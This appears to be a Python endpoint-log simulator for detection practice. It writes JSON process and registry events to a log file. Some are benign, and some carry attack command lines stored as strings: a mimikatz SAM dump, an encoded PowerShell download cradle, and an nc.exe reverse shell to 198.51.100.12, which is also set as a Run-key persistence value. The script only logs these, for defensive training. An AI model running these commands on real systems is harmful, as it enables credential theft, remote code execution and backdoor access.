import os
import time
import random
import json
from datetime import datetime

os.makedirs("logs", exist_ok=True)
LOG_FILE = "logs/endpoint.log"

HOSTS = ["workstation-admin", "finance-pc", "hr-laptop", "dev-box"]
USERS = ["jdoe", "asmith", "lking", "admin_local"]

NORMAL_PROCESSES = [
    {"name": "chrome.exe", "cmdline": "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe --type=renderer"},
    {"name": "outlook.exe", "cmdline": "C:\\Program Files\\Microsoft Office\\root\\Office16\\outlook.exe"},
    {"name": "slack.exe", "cmdline": "C:\\Users\\{user}\\AppData\\Local\\slack\\slack.exe"},
    {"name": "git.exe", "cmdline": "C:\\Program Files\\Git\\bin\\git.exe status"},
    {"name": "vscode.exe", "cmdline": "C:\\Users\\{user}\\AppData\\Local\\Programs\\Microsoft VS Code\\Code.exe"},
    {"name": "python.exe", "cmdline": "python.exe -m pip install flask"}
]

MALWARE_PROCESSES = [
    {"name": "mimikatz.exe", "cmdline": "C:\\temp\\mimikatz.exe privilege::debug lsadump::sam exit"},
    {"name": "powershell.exe", "cmdline": "powershell.exe -ExecutionPolicy Bypass -windowstyle hidden -enc aWV4IChOZXctT2JqZWN0IE5ldC5XZWJDbGllbnQpLkRvd25sb2FkU3RyaW5nKCdodHRwOi8vMjAzLjAuMTEzLjUvcGF5bG9hZCcp"},
    {"name": "nc.exe", "cmdline": "C:\\windows\\temp\\nc.exe -e cmd.exe 198.51.100.12 4444"},
    {"name": "whoami.exe", "cmdline": "whoami /priv"}
]

def generate_log_line():
    now = datetime.now().isoformat()
    host = random.choice(HOSTS)
    user = random.choice(USERS)
    
    rand = random.random()
    if rand < 0.85:
        # Normal process creation
        proc = random.choice(NORMAL_PROCESSES)
        cmd = proc["cmdline"].format(user=user)
        event = {
            "timestamp": now,
            "host": host,
            "event_type": "process_creation",
            "user": user,
            "process_name": proc["name"],
            "cmdline": cmd,
            "details": "Process spawned successfully"
        }
    elif rand < 0.95:
        # Normal registry check or minor change
        event = {
            "timestamp": now,
            "host": host,
            "event_type": "registry_change",
            "user": user,
            "process_name": "explorer.exe",
            "target_path": "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Advanced\\Hidden",
            "action": "Modified",
            "details": "Value set to 1"
        }
    elif rand < 0.98:
        # Malicious process creation
        proc = random.choice(MALWARE_PROCESSES)
        event = {
            "timestamp": now,
            "host": host,
            "event_type": "process_creation",
            "user": "SYSTEM" if "mimikatz" in proc["name"] else user,
            "process_name": proc["name"],
            "cmdline": proc["cmdline"],
            "details": "Process spawned with elevated privileges"
        }
    else:
        # Malicious registry persistence change
        event = {
            "timestamp": now,
            "host": host,
            "event_type": "registry_change",
            "user": "admin_local",
            "process_name": "reg.exe",
            "target_path": "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater",
            "action": "Created",
            "details": "Value: C:\\windows\\temp\\nc.exe -e cmd.exe 198.51.100.12 4444"
        }
        
    return json.dumps(event) + "\n"

def main():
    print("Starting Endpoint Log Simulator... writing to", LOG_FILE)
    while True:
        try:
            with open(LOG_FILE, "a", encoding="utf-8") as f:
                f.write(generate_log_line())
                f.flush()
            time.sleep(random.uniform(1.0, 3.5))
        except KeyboardInterrupt:
            print("\nEndpoint Log Simulator stopped.")
            break

if __name__ == "__main__":
    main()
